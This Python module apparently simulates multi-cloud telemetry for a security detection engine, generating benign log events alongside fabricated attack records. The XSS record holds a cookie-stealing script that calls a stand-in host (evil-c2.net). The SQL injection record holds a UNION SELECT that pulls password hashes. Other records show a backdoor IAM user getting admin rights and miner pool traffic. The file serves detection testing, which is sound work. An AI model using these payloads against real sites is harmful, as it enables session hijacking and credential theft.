"""
Multi-Cloud Traffic and Attack Simulation Engine.
Generates realistic multi-cloud telemetry and simulated adversary attacks.
"""
import random
import time
from datetime import datetime, timezone, timedelta
from typing import Dict, Any, List

BENIGN_LOCATIONS = [
    {"country": "United States", "city": "Ashburn", "lat": 39.0438, "lon": -77.4874},
    {"country": "United States", "city": "San Jose", "lat": 37.3382, "lon": -121.8863},
    {"country": "United Kingdom", "city": "London", "lat": 51.5074, "lon": -0.1278},
    {"country": "Germany", "city": "Frankfurt", "lat": 50.1109, "lon": 8.6821},
    {"country": "Singapore", "city": "Singapore", "lat": 1.3521, "lon": 103.8198},
    {"country": "Japan", "city": "Tokyo", "lat": 35.6762, "lon": 139.6503},
    {"country": "India", "city": "Bengaluru", "lat": 12.9716, "lon": 77.5946}
]

BENIGN_USERS = [
    "devops_alex", "eng_priya", "data_david", "cloud_admin_sarah",
    "qa_marcus", "frontend_dev_chen", "service_account_k8s"
]

BENIGN_AWS_ACTIONS = [
    ("DescribeInstances", "/ec2/v2/DescribeInstances", "filters=[state:running]"),
    ("GetItem", "/dynamodb/v1/GetItem", "TableName=ProductCatalog"),
    ("GetObject", "/s3/v1/GetObject", "Bucket=prod-assets-static&key=logo.png"),
    ("ListQueues", "/sqs/v1/ListQueues", "QueueNamePrefix=order-processing"),
    ("GetCallerIdentity", "/sts/v1/GetCallerIdentity", "account=123456789012")
]

BENIGN_WEB_ENDPOINTS = [
    ("GET /api/v1/health", 200, "status=healthy"),
    ("GET /api/v1/products", 200, "limit=20&page=1"),
    ("GET /dashboard/overview", 200, "tenant_id=enterprise-44"),
    ("POST /api/v1/telemetry", 201, "event=user_click&component=nav_bar"),
    ("GET /static/bundle.min.js", 200, "cache=hit")
]

class CloudSimulator:
    def __init__(self, engine):
        self.engine = engine

    def generate_benign_event(self) -> Dict[str, Any]:
        """Generate a single realistic benign cloud log event."""
        provider = random.choice(["AWS", "Azure", "GCP", "Linux Server", "Web / API Gateway"])
        loc = random.choice(BENIGN_LOCATIONS)
        user = random.choice(BENIGN_USERS)
        
        now = datetime.now(timezone.utc)
        source_ip = f"198.51.{random.randint(10, 200)}.{random.randint(2, 250)}"

        if provider == "AWS":
            action, uri, payload = random.choice(BENIGN_AWS_ACTIONS)
            service = "CloudTrail"
            status = "SUCCESS"
            status_code = 200
        elif provider == "Web / API Gateway":
            action, status_code, payload = random.choice(BENIGN_WEB_ENDPOINTS)
            service = "NGINX"
            uri = action.split(" ")[1] if " " in action else "/api"
            status = "SUCCESS" if status_code < 400 else "FAILURE"
        elif provider == "Linux Server":
            action = "Accepted publickey"
            service = "SSH Auth"
            uri = "ssh:22"
            status = "SUCCESS"
            status_code = 0
            payload = f"Accepted publickey for {user} port {random.randint(40000, 60000)} ssh2: ED25519"
        elif provider == "Azure":
            action = "Microsoft.Storage/storageAccounts/listKeys/action"
            service = "ActivityLogs"
            uri = "/subscriptions/prod-sub/resourceGroups/core/providers/Microsoft.Storage"
            status = "SUCCESS"
            status_code = 200
            payload = "storageAccount=dataanalytics"
        else: # GCP
            action = "google.cloud.bigquery.v2.JobService.InsertJob"
            service = "AuditLogs"
            uri = "/bigquery/v2/projects/my-prod/jobs"
            status = "SUCCESS"
            status_code = 200
            payload = "query=SELECT COUNT(*) FROM `sales.orders`"

        log_data = {
            "timestamp": now,
            "cloud_provider": provider,
            "service": service,
            "source_ip": source_ip,
            "source_country": loc["country"],
            "source_city": loc["city"],
            "source_lat": loc["lat"],
            "source_lon": loc["lon"],
            "user_identity": user,
            "action": action,
            "status": status,
            "status_code": status_code,
            "request_uri": uri,
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "payload_snippet": payload,
            "raw_log": f"{provider} {service} [{now.isoformat()}] {user} {action} {status}"
        }
        return self.engine.process_log(log_data)

    def simulate_attack_aws_tampering(self) -> Dict[str, Any]:
        """Simulate CloudTrail logging suppression."""
        log_data = {
            "timestamp": datetime.now(timezone.utc),
            "cloud_provider": "AWS",
            "service": "CloudTrail",
            "source_ip": "185.220.101.5",
            "source_country": "Germany",
            "source_city": "Frankfurt",
            "source_lat": 50.1109,
            "source_lon": 8.6821,
            "user_identity": "compromised_admin_key",
            "action": "StopLogging",
            "status": "SUCCESS",
            "status_code": 200,
            "request_uri": "/cloudtrail/v1/StopLogging",
            "user_agent": "aws-cli/2.9.15 Python/3.9.11",
            "payload_snippet": "trailName=Production-MultiRegion-Security-Audit-Trail",
            "raw_log": '{"eventName": "StopLogging", "eventSource": "cloudtrail.amazonaws.com", "userIdentity": {"type": "IAMUser", "userName": "compromised_admin_key"}}'
        }
        return self.engine.process_log(log_data)

    def simulate_attack_ssh_brute_force(self) -> List[Dict[str, Any]]:
        """Simulate a burst of failed SSH login attempts from an adversary scanner."""
        results = []
        attacker_ip = "45.155.205.233"
        now = datetime.now(timezone.utc)
        
        usernames = ["root", "admin", "ubuntu", "test", "postgres"]
        for i, target in enumerate(usernames):
            log_data = {
                "timestamp": now - timedelta(seconds=(5 - i) * 8),
                "cloud_provider": "Linux Server",
                "service": "SSH Auth",
                "source_ip": attacker_ip,
                "source_country": "Russia",
                "source_city": "Moscow",
                "source_lat": 55.7558,
                "source_lon": 37.6173,
                "user_identity": target,
                "action": "Failed password",
                "status": "FAILURE",
                "status_code": 401,
                "request_uri": "ssh:22",
                "user_agent": "libssh2_1.10.0",
                "payload_snippet": f"Failed password for invalid user {target} port {45100 + i}",
                "raw_log": f"sshd[{1200+i}]: Failed password for invalid user {target} from {attacker_ip} port {45100+i} ssh2"
            }
            res = self.engine.process_log(log_data)
            results.append(res)
        return results

    def simulate_attack_sqli(self) -> Dict[str, Any]:
        """Simulate SQL injection against Web API Gateway."""
        log_data = {
            "timestamp": datetime.now(timezone.utc),
            "cloud_provider": "Web / API Gateway",
            "service": "NGINX",
            "source_ip": "194.26.29.112",
            "source_country": "Netherlands",
            "source_city": "Amsterdam",
            "source_lat": 52.3676,
            "source_lon": 4.9041,
            "user_identity": "anonymous",
            "action": "GET /api/v2/customer_orders",
            "status": "FAILURE",
            "status_code": 500,
            "request_uri": "/api/v2/customer_orders?order_id=101%20UNION%20SELECT%20null,username,password_hash,null%20FROM%20users--",
            "user_agent": "sqlmap/1.7#dev",
            "payload_snippet": "order_id=101 UNION SELECT null,username,password_hash,null FROM users--",
            "raw_log": '194.26.29.112 - - [19/Oct/2026:17:15:00] "GET /api/v2/customer_orders?order_id=101%20UNION%20SELECT... HTTP/1.1" 500'
        }
        return self.engine.process_log(log_data)

    def simulate_attack_xss(self) -> Dict[str, Any]:
        """Simulate Stored/Reflected XSS script injection."""
        log_data = {
            "timestamp": datetime.now(timezone.utc),
            "cloud_provider": "Web / API Gateway",
            "service": "NGINX",
            "source_ip": "185.191.171.12",
            "source_country": "France",
            "source_city": "Paris",
            "source_lat": 48.8566,
            "source_lon": 2.3522,
            "user_identity": "attacker_session",
            "action": "POST /api/v1/comments",
            "status": "FAILURE",
            "status_code": 400,
            "request_uri": "/api/v1/comments",
            "user_agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0)",
            "payload_snippet": 'comment=<script>fetch("http://evil-c2.net/steal?c="+document.cookie)</script>',
            "raw_log": 'POST /api/v1/comments HTTP/1.1 400 payload=<script>fetch("http://evil-c2.net/steal?c="+document.cookie)</script>'
        }
        return self.engine.process_log(log_data)

    def simulate_attack_iam_privesc(self) -> Dict[str, Any]:
        """Simulate AWS IAM privilege escalation with AdministratorAccess."""
        log_data = {
            "timestamp": datetime.now(timezone.utc),
            "cloud_provider": "AWS",
            "service": "CloudTrail",
            "source_ip": "194.26.29.112",
            "source_country": "Netherlands",
            "source_city": "Amsterdam",
            "source_lat": 52.3676,
            "source_lon": 4.9041,
            "user_identity": "arn:aws:iam::123456789012:user/backdoor_user",
            "action": "AttachUserPolicy",
            "status": "SUCCESS",
            "status_code": 200,
            "request_uri": "/iam/v1/AttachUserPolicy",
            "user_agent": "Boto3/1.26.0 Python/3.10",
            "payload_snippet": "policyArn=arn:aws:iam::aws:policy/AdministratorAccess&userName=backdoor_user",
            "raw_log": '{"eventName": "AttachUserPolicy", "requestParameters": {"policyArn": "arn:aws:iam::aws:policy/AdministratorAccess", "userName": "backdoor_user"}}'
        }
        return self.engine.process_log(log_data)

    def simulate_attack_impossible_travel(self) -> List[Dict[str, Any]]:
        """Simulate a user logging in from New York, then Tokyo 5 minutes later."""
        results = []
        now = datetime.now(timezone.utc)
        user = "lead_architect_john"
        
        # 1. Login in New York
        log_ny = {
            "timestamp": now - timedelta(minutes=5),
            "cloud_provider": "AWS",
            "service": "CloudTrail",
            "source_ip": "72.229.28.185",
            "source_country": "United States",
            "source_city": "New York",
            "source_lat": 40.7128,
            "source_lon": -74.0060,
            "user_identity": user,
            "action": "ConsoleLogin",
            "status": "SUCCESS",
            "status_code": 200,
            "request_uri": "/signin",
            "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
            "payload_snippet": "MFAUsed=Yes&LoginSuccess=True",
            "raw_log": f'{{"eventName": "ConsoleLogin", "userIdentity": "{user}", "location": "New York, US"}}'
        }
        results.append(self.engine.process_log(log_ny))

        # 2. Login in Tokyo 5 minutes later (Distance ~10,800 km in 5 mins -> Velocity ~130,000 km/h)
        log_tokyo = {
            "timestamp": now,
            "cloud_provider": "AWS",
            "service": "CloudTrail",
            "source_ip": "133.242.18.20",
            "source_country": "Japan",
            "source_city": "Tokyo",
            "source_lat": 35.6762,
            "source_lon": 139.6503,
            "user_identity": user,
            "action": "ConsoleLogin",
            "status": "SUCCESS",
            "status_code": 200,
            "request_uri": "/signin",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "payload_snippet": "MFAUsed=No&LoginSuccess=True",
            "raw_log": f'{{"eventName": "ConsoleLogin", "userIdentity": "{user}", "location": "Tokyo, Japan"}}'
        }
        results.append(self.engine.process_log(log_tokyo))
        return results

    def simulate_attack_cryptominer(self) -> Dict[str, Any]:
        """Simulate Cloud Resource Hijacking with Monero cryptominer traffic."""
        log_data = {
            "timestamp": datetime.now(timezone.utc),
            "cloud_provider": "AWS",
            "service": "VPC Flow Logs",
            "source_ip": "103.145.13.18",
            "source_country": "Vietnam",
            "source_city": "Hanoi",
            "source_lat": 21.0285,
            "source_lon": 105.8542,
            "user_identity": "ec2-instance-i-0abc1234def5678",
            "action": "Outbound Connection: Port 3333",
            "status": "SUCCESS",
            "status_code": 200,
            "request_uri": "stratum+tcp://xmr.pool-hash.org:3333",
            "user_agent": "xmrig/6.18.0",
            "payload_snippet": '{"method":"login","params":{"login":"48edfHu7V9Z8...","pass":"x","agent":"XMRig/6.18.0"}}',
            "raw_log": 'OUTBOUND TCP 10.0.1.25:48120 -> 103.145.13.18:3333 stratum+tcp://xmr.pool-hash.org:3333'
        }
        return self.engine.process_log(log_data)
